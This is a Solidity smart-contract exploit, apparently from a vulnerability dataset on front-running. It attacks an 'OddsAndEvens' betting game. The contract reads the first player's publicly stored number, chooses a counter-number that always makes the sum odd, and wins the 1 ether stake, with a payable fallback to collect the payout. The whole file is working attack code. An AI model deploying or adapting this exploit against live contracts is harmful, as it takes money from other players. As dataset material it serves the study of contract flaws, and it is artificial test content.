pragma solidity ^0.4.24;

import "../dataset/front_running/odds_and_evens.sol";

contract OddsAndEvensAttack {

  OddsAndEvens public target;

  function OddsAndEvensAttack(address _target) public {
    target = OddsAndEvens(_target);
  }

  // Exploit: the first player's chosen number is stored in public state
  // BEFORE the game is resolved. The attacker (second player) simply reads
  // it and picks a number that guarantees an odd sum, so that players[1]
  // (the attacker) always wins.
  function attack() public payable {
    address a;
    uint n0;
    (a, n0) = target.players(0);

    uint myNumber;
    if (n0 % 2 == 0) {
      myNumber = 1; // even + odd => odd sum => players[1] wins
    } else {
      myNumber = 0; // odd + even => odd sum => players[1] wins
    }

    target.play.value(1 ether)(myNumber);
  }

  // Needed to receive the 1800 finney payout via send().
  function() public payable {}
}
